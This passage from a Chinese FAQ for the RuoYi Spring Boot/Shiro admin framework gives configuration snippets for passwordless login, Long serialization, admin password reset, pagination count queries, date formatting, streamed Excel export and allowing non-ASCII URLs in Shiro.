5、在对应的登录方法中传入`LoginType.NOPASSWD`调用

 UserToken token = new UserToken(username, LoginType.NOPASSWD);
 Subject subject = SecurityUtils.getSubject();
 subject.login(token);

## 如何处理Long类型精度丢失问题

当字段实体类为`Long`类型且值超过前端`js`显示的长度范围时会导致前端回显错误，解决方案如下

1、使用`JsonSerialize`注解序列化的时候把Long自动转为`String`（针对单个属性）

 import com.fasterxml.jackson.databind.annotation.JsonSerialize;
 import com.fasterxml.jackson.databind.ser.std.ToStringSerializer;

 @JsonSerialize(using = ToStringSerializer.class)
 private Long xxx;

2、添加`JacksonConfig`配置全局序列化（针对所有属性）

 package com.ruoyi.framework.config;

 import org.springframework.context.annotation.Bean;
 import org.springframework.context.annotation.Configuration;
 import org.springframework.http.converter.json.Jackson2ObjectMapperBuilder;
 import org.springframework.http.converter.json.MappingJackson2HttpMessageConverter;
 import com.fasterxml.jackson.annotation.JsonInclude;
 import com.fasterxml.jackson.databind.MapperFeature;
 import com.fasterxml.jackson.databind.ObjectMapper;
 import com.fasterxml.jackson.databind.module.SimpleModule;
 import com.fasterxml.jackson.databind.ser.std.ToStringSerializer;

 /**
 * Jackson配置
 *
 * @author ruoyi
 *
 */
 @Configuration
 public class JacksonConfig
 {
 @Bean
 public MappingJackson2HttpMessageConverter jackson2HttpMessageConverter()
 {
 final Jackson2ObjectMapperBuilder builder = new Jackson2ObjectMapperBuilder();
 builder.serializationInclusion(JsonInclude.Include.NON_NULL);
 final ObjectMapper objectMapper = builder.build();
 SimpleModule simpleModule = new SimpleModule();
 // Long 转为 String 防止 js 丢失精度
 simpleModule.addSerializer(Long.class, ToStringSerializer.instance);
 objectMapper.registerModule(simpleModule);
 // 忽略 transient 关键词属性
 objectMapper.configure(MapperFeature.PROPAGATE_TRANSIENT_MARKER, true);
 return new MappingJackson2HttpMessageConverter(objectMapper);
 }
 }

## 如何修改超级管理员登录密码

1、如果是自己知道超级管理员的密码且需要修改的情况。
默认口令 `admin/admin123`，可以登录后在首页个人中心修改密码。

2、如果自己忘记了超级管理员的密码可以重新生成秘钥替换数据库密码。

 public static void main(String[] args)
 {
 // 第一个参数为账户名 第二个参数为密码 第三个参数为盐对应用户表salt（如果没有可以不用填）
 	System.out.println(new PasswordService().encryptPassword("admin", "admin123", "111111"));
 }

## 如何修改数据监控登录账户密码

控制台管理用户名和密码默认为`ruoyi/123456`

找到`ruoyi-admin\src\main\resources`下面的`application-druid.yml`配置文件

找到如下节点配置，设置控制台账号密码

## 分页插件如何手写count查询支持

增加`countSuffix` count 查询后缀配置参数，该参数是针对`PageInterceptor`配置的，默认值为`_COUNT`。

分页插件会优先通过当前查询的`msId + countSuffix`查找手写的分页查询。

如果存在就使用手写的`count`查询，如果不存在，仍然使用之前的方式自动创建`count`查询。

例如，如果存在下面两个查询：

 <select id="selectLeftjoin" resultType="com.github.pagehelper.model.User">
 select a.id,b.name,a.py from user a
 left join user b on a.id = b.id
 order by a.id
 </select>

 <select id="selectLeftjoin_COUNT" resultType="Long">
 select count(distinct a.id) from user a
 left join user b on a.id = b.id
 </select>

上面的`countSuffix`使用的默认值`_COUNT`，分页插件会自动获取到`selectLeftjoin_COUNT`查询，这个查询需要自己保证结果数正确。

返回值的类型必须是`resultType="Long"`，入参使用的和`selectLeftjoin`查询相同的参数，所以在`SQL`中要按照`selectLeftjoin`的入参来使用。

因为`selectLeftjoin_COUNT`方法是自动调用的，所以不需要在接口提供相应的方法，如果需要单独调用，也可以提供。

## 如何修改成自定义的Cookie名称

在`ShiroConfig`中`sessionManager`方法添加，其中`ruoyi`为设置的`Cookie`名称

 // 自定义 Cookie
 manager.setSessionIdCookie(new SimpleCookie("ruoyi"));

## 如何格式化前端日期时间戳内容

对应一些时间格式需要在前端进行格式化操作情况，解决方案如下

1、后端使用`JsonFormat`注解格式化日期，时间戳`yyyy-MM-dd HH:mm:ss`

 /** 创建时间 */
 @JsonFormat(pattern = "yyyy-MM-dd HH:mm:ss")
 private Date time;

2、前端使用`dateFormat`方法格式化日期，时间戳`yyyy-MM-dd HH:mm:ss`

 {
 	field: 'createTime',
 	title: '创建时间',
 	formatter: function(value, row, index) {
 		return $.common.dateFormat(value, "yyyy-MM-dd HH-mm-ss");
 	}
 },

## 使用https上传文件返回https路径

通过`https`请求进行文件上传却返回`http`的文件链接地址，主要原因是通过`request.getRequestURL`获取导致的。

我们可以在`nginx`配置`location`处加上

 proxy_set_header X-Forwarded-Scheme $scheme;

然后代码通过`request.getHeader("X-Forwarded-Scheme")`获取真实的`scheme`

 String scheme = request.getHeader("X-Forwarded-Scheme");
 String serverName = request.getServerName();
 int port = request.getServerPort();
 String path = request.getContextPath();
 String basePath = scheme + "://" + serverName + path;

## 使用Velocity模板引擎兼容$符号

当我们服务器端使用`velocity`模板来渲染前端页面的时候，而前端使用jquery,vue,angular等等也使用$运算符渲染变量，那么就会产生冲突， 对于这种特殊情况需要加入新的指令`#[[您前端不需要让velocity处理的内容]]#`，可以完美解决这个问题。

示例：

 // 无法解析
 let list = (params) => vm.$u.get("/${moduleName}/${businessName}/list", params);

 // 正常解析
 let list = (params) => vm.#[[$u]]#.get("/${moduleName}/${businessName}/list", params);

## 如何解决多数据源事务的一致性

[参考集成atomikos实现分布式事务](../document/cjjc.html#集成atomikos实现分布式事务)

## 如何优雅的关闭后台系统服务

[参考集成actuator实现优雅关闭应用](../document/cjjc.html#集成actuator实现优雅关闭应用)

## 如何使用Redis实现集群会话管理

[参考集成Redis实现集群会话](../document/cjjc.html#参考集成Redis实现集群会话)

## 如何使用Jwt实现登录授权访问控制

[参考集成Jwt实现登录授权访问](../document/cjjc.html#集成Jwt实现登录授权访问)

## 如何解决导出使用下载插件出现异常

导出文件的逻辑是先创建一个临时文件，等待前端请求下载结束后马上删除这个临时文件。但是有些下载插件，例如迅雷（他们是二次下载），这个时候文件已经删除，会导致异常，找不到文件。

解决方案：如果有硬性要求话，可以把所有的导出都改成流的形式返回给前端，不采用临时文件的方法。

 // 默认的post请求 生成临时文件
 @PostMapping("/export")
 @ResponseBody
 public AjaxResult export(Xxxx xxxx)
 {
 	List<Xxxx> list = xxxxService.selectXxxxList(xxxx);
 	ExcelUtil<Xxxx> util = new ExcelUtil<Xxxx>(Xxxx.class);
 	return util.exportExcel(list, "xxxx");
 }

修改相关导出文件`java`代码和`ry-ui.js`通用导出方法

 // 通过流的形式返回给前端
 @GetMapping("/export")
 @ResponseBody
 public void export(HttpServletResponse response, Xxxx xxxx) throws IOException
 {
 	List<Xxxx> list = xxxxService.selectXxxxList(xxxx);
 	ExcelUtil<Xxxx> util = new ExcelUtil<Xxxx>(Xxxx.class);
 	util.exportExcel(response, list, "xxxx");
 }

 // ry-ui.js导出数据修改成get请求方式
 exportExcel: function(formId) {
 	table.set();
 	$.modal.confirm("确定导出所有" + table.options.modalName + "吗？", function() {
 		var currentId = $.common.isEmpty(formId) ? $('form').attr('id') : formId;
 		var params = $("#" + table.options.id).bootstrapTable('getOptions');
 		var dataParam = $("#" + currentId).serializeArray();
 		dataParam.push({ "name": "orderByColumn", "value": params.sortName });
 		dataParam.push({ "name": "isAsc", "value": params.sortOrder });
 		window.location.href = table.options.exportUrl + "?" + $.param(dataParam);
 	});
 },

## 如何解决请求地址存在中文出现异常

`shrio1.7.0`版本才会出现，对于请求地址需要中文的情况下可以做以下处理。

1、自定义`CustomShiroFilterFactoryBean.java`，设置`setBlockNonAscii`属性为`false`

 package com.ruoyi.framework.config;

 import org.apache.shiro.spring.web.ShiroFilterFactoryBean;
 import org.apache.shiro.web.filter.InvalidRequestFilter;
 import org.apache.shiro.web.filter.mgt.DefaultFilter;
 import org.apache.shiro.web.filter.mgt.FilterChainManager;
 import org.apache.shiro.web.filter.mgt.FilterChainResolver;
 import org.apache.shiro.web.filter.mgt.PathMatchingFilterChainResolver;
 import org.apache.shiro.web.mgt.WebSecurityManager;
 import org.apache.shiro.web.servlet.AbstractShiroFilter;
 import org.apache.shiro.mgt.SecurityManager;
 import org.springframework.beans.factory.BeanInitializationException;
 import javax.servlet.Filter;
 import java.util.Map;

 /**
 * 自定义ShiroFilterFactoryBean解决资源中文路径问题
 *
 * @author ruoyi
 */
 public class CustomShiroFilterFactoryBean extends ShiroFilterFactoryBean
 {
 @Override
 public Class<MySpringShiroFilter> getObjectType()
 {
 return MySpringShiroFilter.class;
 }

 @Override
 protected AbstractShiroFilter createInstance() throws Exception
 {

 SecurityManager securityManager = getSecurityManager();
 if (securityManager == null)
 {
 String msg = "SecurityManager property must be set.";
 throw new BeanInitializationException(msg);
 }

 if (!(securityManager instanceof WebSecurityManager))
 {
 String msg = "The security manager does not implement the WebSecurityManager interface.";
 throw new BeanInitializationException(msg);
 }

 FilterChainManager manager = createFilterChainManager();
 // Expose the constructed FilterChainManager by first wrapping it in a
 // FilterChainResolver implementation. The AbstractShiroFilter implementations
 // do not know about FilterChainManagers - only resolvers:
 PathMatchingFilterChainResolver chainResolver = new PathMatchingFilterChainResolver();
 chainResolver.setFilterChainManager(manager);

 Map<String, Filter> filterMap = manager.getFilters();
 Filter invalidRequestFilter = filterMap.get(DefaultFilter.invalidRequest.name());
 if (invalidRequestFilter instanceof InvalidRequestFilter)
 {
 // 此处是关键,设置false跳过URL携带中文400，servletPath中文校验bug
 ((InvalidRequestFilter) invalidRequestFilter).setBlockNonAscii(false);
 }
 // Now create a concrete ShiroFilter instance and apply the acquired SecurityManager and built
 // FilterChainResolver. It doesn't matter that the instance is an anonymous inner class
 // here - we're just using it because it is a concrete AbstractShiroFilter instance that accepts
 // injection of the SecurityManager and FilterChainResolver:
 return new MySpringShiroFilter((WebSecurityManager) securityManager, chainResolver);
 }

 private static final class MySpringShiroFilter extends AbstractShiroFilter
 {
 protected MySpringShiroFilter(WebSecurityManager webSecurityManager, FilterChainResolver resolver)
 {
 if (webSecurityManager == null)
 {
 throw new IllegalArgumentException("WebSecurityManager property cannot be null.");
 }
 else
 {
 this.setSecurityManager(webSecurityManager);
 if (resolver != null)
 {
 this.setFilterChainResolver(resolver);
 }
 }
 }
 }
 }

2、替换`ShiroConfig.java`中的过滤器配置为自定义

 // 默认的
 ShiroFilterFactoryBean shiroFilterFactoryBean = new ShiroFilterFactoryBean();

 ShiroFilterFactoryBean更换为CustomShiroFilterFactoryBean

 // 自定义的
 CustomShiroFilterFactoryBean shiroFilterFactoryBean = new CustomShiroFilterFactoryBean();

---

## 捐赠支持
